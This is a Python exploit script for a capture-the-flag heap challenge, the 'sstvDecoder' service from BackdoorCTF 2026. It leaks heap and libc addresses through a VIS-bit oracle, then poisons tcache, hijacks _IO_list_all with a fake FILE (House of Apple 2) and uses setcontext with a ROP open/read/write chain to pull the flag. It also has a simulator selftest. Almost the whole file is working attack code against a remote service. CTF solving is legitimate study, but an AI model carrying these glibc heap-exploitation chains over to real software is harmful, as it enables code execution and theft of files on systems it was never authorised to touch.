#!/usr/bin/env python3
"""sstvDecoder exploit (BackdoorCTF 2026).

Stage 1: leak heap base>>12 through the SSTV VIS-bit oracle (tcache fd).
Stage 2: leak libc (unsorted fd) through the same oracle.
Stage 3: tcache poisoning -> _IO_list_all -> FSOP (House of Apple 2)
         -> setcontext -> ROP open/read/write of the flag.

Usage:
  python exploit.py            # attack the remote service
  python exploit.py --selftest # run the same op sequence on the heap simulator
"""
import os, re, sys, time, random, struct, socket

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from client import Client, HOST, PORT
from heapsim import HeapSim, p64, u64, WS
import sim_full, sim_stage3
from sim_stage3 import build_region_b, choose_target, IO_LIST_ALL, verify_fsop

UNSORTED_OFF = 0x204b20
RATE = 500
W = int(0.03 * RATE)
B = int(0.01 * RATE)
POS0 = 2 * int(0.3 * RATE) + int(0.01 * RATE) + W


class Retry(Exception):
    pass


class Fatal(Exception):
    pass


def has_ws(b):
    return any(x in WS for x in b)


class RemoteSim:
    """Menu-protocol client that mimics the HeapSim interface used by the oracles.

    Commands are pipelined: upload/unload just append their full stdin byte
    sequence to a pending buffer (the menu reads sequentially from stdin, so we
    do not need to wait for intermediate prompts).  The buffer is flushed when a
    result is required (convert / sync / quit), which keeps the number of
    network round trips at one per query.
    """

    def __init__(self, host=HOST, port=PORT, timeout=15.0, verbose=True):
        self.c = Client(host, port, timeout=timeout)
        try:
            self.c.s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        except Exception:
            pass
        self.c.s.settimeout(5.0)
        self.buf = b''
        self._wait(b'> ', 5.0, 'banner')
        self.slots = [None, None, None]
        self.verbose = verbose
        self.nops = 0
        self.pending = bytearray()
        self.ops = []

    @staticmethod
    def goertzel(samples, pos, count, rate, freq):
        return HeapSim.goertzel(samples, pos, count, rate, freq)

    def _wait(self, needle, timeout=15.0, what=''):
        self.c.s.settimeout(timeout)
        while needle not in self.buf:
            try:
                chunk = self.c.s.recv(65536)
            except socket.timeout:
                raise RuntimeError('timeout waiting for %r (%s), buffered=%r'
                                   % (needle, what, self.buf[-300:]))
            if not chunk:
                raise RuntimeError('connection closed waiting for %r (%s), buffered=%r'
                                   % (needle, what, self.buf[-300:]))
            self.buf += chunk
        i = self.buf.find(needle)
        out = self.buf[:i]
        self.buf = self.buf[i + len(needle):]
        return out

    def _drain(self, timeout=1.0):
        self.c.s.settimeout(timeout)
        while True:
            try:
                chunk = self.c.s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            self.buf += chunk
        out = self.buf
        self.buf = b''
        return out

    def close(self):
        try:
            self.c.close()
        except Exception:
            pass

    def _queue(self, data, op):
        self.pending += data
        self.ops.append(op)

    def flush(self):
        if not self.ops:
            return []
        data = bytes(self.pending)
        self.pending.clear()
        ops = self.ops
        self.ops = []
        self.c.send(data)
        segs = []
        for op in ops:
            seg = self._wait(b'> ', 30.0, str(op))
            kind = op[0]
            if kind == 'upload':
                exp = ('uploaded into slot %d' % op[1]).encode()
                if exp not in seg:
                    raise RuntimeError('upload mismatch: expected %r got %r' % (exp, seg[-250:]))
            elif kind == 'unload':
                exp = ('slot %d released' % op[1]).encode()
                if exp not in seg:
                    raise RuntimeError('unload mismatch: expected %r got %r' % (exp, seg[-250:]))
            segs.append(seg)
        self.nops += len(ops)
        if self.verbose and self.nops and self.nops % 40 < len(ops):
            print('    ... %d ops' % self.nops, flush=True)
        return segs

    def sync(self):
        return self.flush()

    def upload(self, name, size, data, notes):
        assert len(data) == size, (len(data), size)
        if has_ws(name):
            raise RuntimeError('whitespace in name %r' % name)
        if has_ws(notes):
            bad = [i for i, b in enumerate(notes) if b in WS]
            raise RuntimeError('whitespace in notes at %r' % bad[:8])
        slot = next((i for i, s in enumerate(self.slots) if s is None), None)
        if slot is None:
            return 'no free slots'
        cmd = (b'1\n' + name + b'\n' + str(size).encode() + b'\n' + data
               + notes + b'\n')
        self._queue(cmd, ('upload', slot, size))
        self.slots[slot] = {'size': size, 'name': name, 'notes': notes}
        return 'uploaded into slot %d' % slot

    def unload(self, idx):
        if self.slots[idx] is None:
            return 'invalid slot'
        self._queue(b'3\n' + str(idx).encode() + b'\n', ('unload', idx, None))
        self.slots[idx] = None
        return 'slot %d released' % idx

    def _parse_convert(self, seg):
        m = re.search(rb'vis=(-?\d+)', seg)
        if m:
            v = int(m.group(1))
            return 'decoded' if v == 8 else 'vis=%d' % v
        if b'Your image was decoded successfully' in seg:
            return 'decoded'
        if b'could not find SSTV header' in seg:
            return 'could not find SSTV header'
        if b'invalid wav file' in seg:
            return 'invalid wav file'
        raise RuntimeError('unexpected convert output: %r' % seg[-300:])

    def convert(self, idx):
        if self.slots[idx] is None:
            return 'invalid slot'
        self._queue(b'2\n' + str(idx).encode() + b'\n', ('convert', idx, None))
        segs = self.flush()
        return self._parse_convert(segs[-1])

    def quit(self):
        if self.ops:
            self.flush()
        self.c.send(b'4\n')
        return self._drain(timeout=5.0)


def leak_phases(sim, rng, verbose=True):
    """Initial layout + stage 1 (heap K) + stage 2 (libc pointer P)."""
    pr = (lambda *a: print(*a, flush=True)) if verbose else (lambda *a: None)
    # ---- initial heap layout ----
    assert sim.upload(b'n', 0x400, b'\x00' * 0x400, b'x') == 'uploaded into slot 0'
    assert sim.upload(b'n', 0x640, b'\x00' * 0x640, b'x') == 'uploaded into slot 1'
    assert sim.upload(b'n', 0x20, b'\x00' * 0x20, b'x') == 'uploaded into slot 2'
    assert sim.unload(1) == 'slot 1 released'
    notes = bytearray(b'A' * 0x698)
    notes[0x18:0x20] = p64(0)
    notes[0x20:0x28] = p64(0x651)
    notes[0x668:0x670] = p64(0)
    notes[0x670:0x678] = p64(0x51)
    assert sim.upload(b'n', 0x640, b'\x00' * 0x640, bytes(notes)) == 'uploaded into slot 1'
    pr('[*] zero-init done (slot2->data low byte zeroed)')

    # ---- stage 1: heap base >> 12 ----
    orc = sim_full.Oracle(sim, 1, rng)
    orc.known = []
    vals = []
    for j in range(3):
        v = sim_full.leak_sample(orc, j, verbose=verbose)
        vals.append(v)
        orc.known = vals
    K = vals[0] | (vals[1] << 16) | (vals[2] << 32)
    H = (K << 12) + 0x2a0
    pr('[*] heap leak: K=%#x  H=%#x' % (K, H))

    # notes payloads in stage 2 embed heap pointers -> need no whitespace bytes
    for name, ptr in (('H+0x450', H + 0x450), ('H+0x50', H + 0x50)):
        if has_ws(p64(ptr)):
            raise Retry('pointer %s=%#x contains whitespace bytes' % (name, ptr))

    # ---- stage 2 setup ----
    pr('[*] stage 2 setup: LC1 upload slot2')
    assert sim.upload(b'n', 0x20, b'\x00' * 0x20, b'x') == 'uploaded into slot 2'  # LC1
    assert sim.unload(1) == 'slot 1 released'                                      # LC2
    pr('[*] stage 2 setup: LC3 upload slot1 (0x640, notes 0x6a0)')
    notes = bytearray(b'A' * 0x6a0)                                                # LC3
    notes[0x18:0x20] = p64(0)
    notes[0x20:0x28] = p64(0x651)
    notes[0x3e0:0x3e8] = p64(0x21)
    notes[0x400:0x408] = p64(0x21)
    notes[0x420:0x428] = p64(0x421)
    notes[0x668:0x670] = p64(0)
    notes[0x670:0x678] = p64(0x51)
    notes[0x698:0x6a0] = p64(H + 0x450)
    assert sim.upload(b'n', 0x640, b'\x00' * 0x640, bytes(notes)) == 'uploaded into slot 1'
    pr('[*] stage 2 setup: LC4 unload0')
    assert sim.unload(0) == 'slot 0 released'                                      # LC4
    pr('[*] stage 2 setup: LC5 upload slot0 (0x400, notes 0x460)')
    notes = bytearray(b'A' * 0x460)                                                # LC5
    notes[0x20:0x28] = p64(0x411)
    notes[0x420:0x428] = p64(0x421)
    notes[0x458:0x460] = p64(H + 0x50)
    assert sim.upload(b'n', 0x400, b'\x00' * 0x400, bytes(notes)) == 'uploaded into slot 0'
    pr('[*] stage 2 setup: LC6 unload2')
    assert sim.unload(2) == 'slot 2 released'                                      # LC6
    pr('[*] stage 2 setup done (T = H+0x450 freed into unsorted)')

    # ---- stage 2 leak: unsorted fd = libc + 0x204b20 ----
    orc2 = sim_full.Oracle(sim, 2, rng)
    orc2.known = []
    vals = []
    for j in range(3):
        v = sim_full.leak_sample(orc2, j, verbose=verbose)
        vals.append(v)
        orc2.known = vals
    P = vals[0] | (vals[1] << 16) | (vals[2] << 32)
    pr('[*] libc leak: P=%#x' % P)
    trace = [{'stage': 1, 'word': j, 'T': t, 'bit': b} for (j, t, b) in orc.trace]
    trace += [{'stage': 2, 'word': j, 'T': t, 'bit': b} for (j, t, b) in orc2.trace]
    return K, H, P, trace


def stage_3(sim, H, K, P, verbose=True):
    """Tcache poisoning -> _IO_list_all -> fake FILE F -> setcontext ROP."""
    pr = (lambda *a: print(*a, flush=True)) if verbose else (lambda *a: None)
    if (P & 0xfff) != 0xb20:
        raise Fatal('unexpected unsorted offset (P&0xfff=%#x); libc mismatch?' % (P & 0xfff))
    libc = P - UNSORTED_OFF
    pr('[*] libc base = %#x' % libc)

    def _sync():
        if hasattr(sim, 'sync'):
            sim.sync()

    # A: consume T (0x420 exact fit), repair struct1 + B1 chunk headers
    data = bytearray(0x410)
    data[0x00:0x08] = p64(0)
    data[0x08:0x10] = p64(0x51)
    data[0x10:0x30] = b'A' * 0x20
    data[0x30:0x38] = p64(H + 0x4b0)
    data[0x38:0x40] = b'x' * 8
    data[0x50:0x58] = p64(0)
    data[0x58:0x60] = p64(0x651)
    assert sim.upload(b'n', 0x410, bytes(data), b'x') == 'uploaded into slot 2'
    _sync()

    # B: free slot1
    assert sim.unload(1) == 'slot 1 released'
    _sync()

    # C: upload Region B (0x1000 from top at H+0xb80) as slot1
    B = H + 0xb80
    paths = [b'flag\x00', b'flag.txt\x00', b'/flag\x00', b'/flag.txt\x00',
             b'./flag\x00', b'/home/ctf/flag\x00', b'/home/ctf/flag.txt\x00']
    region_b, F, S, Wd, V, R, BUF, str_addrs = build_region_b(libc, B, paths)
    assert sim.upload(b'n', 0x1000, region_b, b'x') == 'uploaded into slot 1'
    _sync()

    # D: free T (unsorted) + struct2 (tcache)
    assert sim.unload(2) == 'slot 2 released'
    _sync()

    # D2: split T -> X = H+0x450
    assert sim.upload(b'n', 0x48, b'\x00' * 0x48, b'x') == 'uploaded into slot 2'
    _sync()

    # E: free X + struct2 -> tcache 0x50 [X, struct2]
    assert sim.unload(2) == 'slot 2 released'
    _sync()

    # F: free slot0 -> tcache 0x50 head = H (count 3)
    assert sim.unload(0) == 'slot 0 released'
    _sync()

    # G: upload slot0 with notes overflow poisoning struct2->fd (H+0xb00)
    toff, target, enc = choose_target(libc, K)
    notes = bytearray(b'A' * 0xad8) + p64(enc)
    assert len(notes) == 0xae0
    assert sim.upload(b'n', 0x400, b'\x00' * 0x400, bytes(notes)) == 'uploaded into slot 0'
    _sync()

    # H: upload slot2 -> data = target; write _IO_list_all = F
    payload = bytearray(0x48)
    poff = (libc + IO_LIST_ALL) - target
    assert 0 <= poff <= 0x40
    payload[poff:poff + 8] = p64(F)
    if toff == 0x2054c0:
        payload[0x20:0x24] = struct.pack('<I', 0xfbad2086)
    assert sim.upload(b'n', 0x48, bytes(payload), b'x') == 'uploaded into slot 2'
    _sync()
    pr('[*] _IO_list_all -> F=%#x (write at libc+%#x)' % (F, toff))
    return libc, F, B, target, BUF


def extract_flag(out):
    m = re.search(rb'flag\{[^}\r\n]{1,200}\}', out, re.I)
    if m:
        return m.group(0).decode('latin1')
    m = re.search(rb'[A-Za-z0-9_]{2,32}\{[^}\r\n]{1,200}\}', out)
    if m:
        return m.group(0).decode('latin1')
    return None


def selftest():
    sim = HeapSim(base=0x555555554000, libc=0x7f1234500000)
    rng = random.Random(12345)
    K, H, P, trace = leak_phases(sim, rng, verbose=True)
    assert K == 0x555555554 and P == 0x7f1234704b20
    libc, F, B, target, BUF = stage_3(sim, H, K, P, verbose=True)
    ok, out = verify_fsop(sim, libc, F, BUF)
    print('[*] FSOP verify:', ok)
    print('[*] output:', repr(out[:120]))
    assert ok and b'PWNED!' in out and b'flag{test_flag}' in out
    print('[+] selftest passed')


def attack(verbose=True):
    pr = (lambda *a: print(*a, flush=True)) if verbose else (lambda *a: None)
    for attempt in range(1, 31):
        t_start = time.time()
        pr('[*] attempt %d: connecting to %s:%d' % (attempt, HOST, PORT))
        sim = RemoteSim(verbose=verbose)
        try:
            rng = random.Random(12345)
            K, H, P, trace = leak_phases(sim, rng, verbose=verbose)
            pr('[*] leaks done in %.1fs' % (time.time() - t_start))
            libc, F, B, target, BUF = stage_3(sim, H, K, P, verbose=verbose)
            pr('[*] stage 3 done in %.1fs, triggering exit() via menu 4 ...'
               % (time.time() - t_start))
            out = sim.quit()
            pr('[*] received %d bytes' % len(out))
            print(repr(out[:600]))
            flag = extract_flag(out)
            if flag:
                print('[+] FLAG: %s' % flag)
                with open(os.path.join(HERE, 'flag_output.bin'), 'wb') as f:
                    f.write(out)
                info = {'K': K, 'H': H, 'P': P, 'libc': libc, 'F': F, 'B': B,
                        'target': target, 'flag': flag, 'flag_off': out.find(flag.encode()),
                        'out_len': len(out), 'trace': trace,
                        'words': {'K': [K & 0xffff, (K >> 16) & 0xffff, (K >> 32) & 0xffff],
                                  'P': [P & 0xffff, (P >> 16) & 0xffff, (P >> 32) & 0xffff]}}
                with open(os.path.join(HERE, 'leak_trace.json'), 'w') as f:
                    import json
                    json.dump(info, f, indent=1)
                with open(os.path.join(HERE, 'solve_out.txt'), 'w') as f:
                    f.write('K=%#x H=%#x\n' % (K, H))
                    f.write('P=%#x libc=%#x\n' % (P, libc))
                    f.write('F=%#x target=%#x\n' % (F, target))
                    f.write('flag=%s (offset %d in %d bytes)\n' % (flag, out.find(flag.encode()), len(out)))
                    body = out[7:]
                    for i in range(0, len(body), 0x100):
                        chunk = body[i:i + 0x100]
                        f.write('chunk %d: %r\n' % (i // 0x100, chunk.rstrip(b'\x00')[:160]))
                return flag, out
            raise RuntimeError('no flag in output: %r' % out[:600])
        except Retry as ex:
            pr('[!] retry: %s' % ex)
        except Fatal:
            raise
        except (RuntimeError, OSError, ConnectionError) as ex:
            import traceback
            pr('[!] attempt %d failed after %.1fs: %s' % (attempt, time.time() - t_start, ex))
            traceback.print_exc()
        finally:
            sim.close()
    raise SystemExit('[-] all attempts failed')


if __name__ == '__main__':
    if '--selftest' in sys.argv:
        selftest()
    else:
        attack()
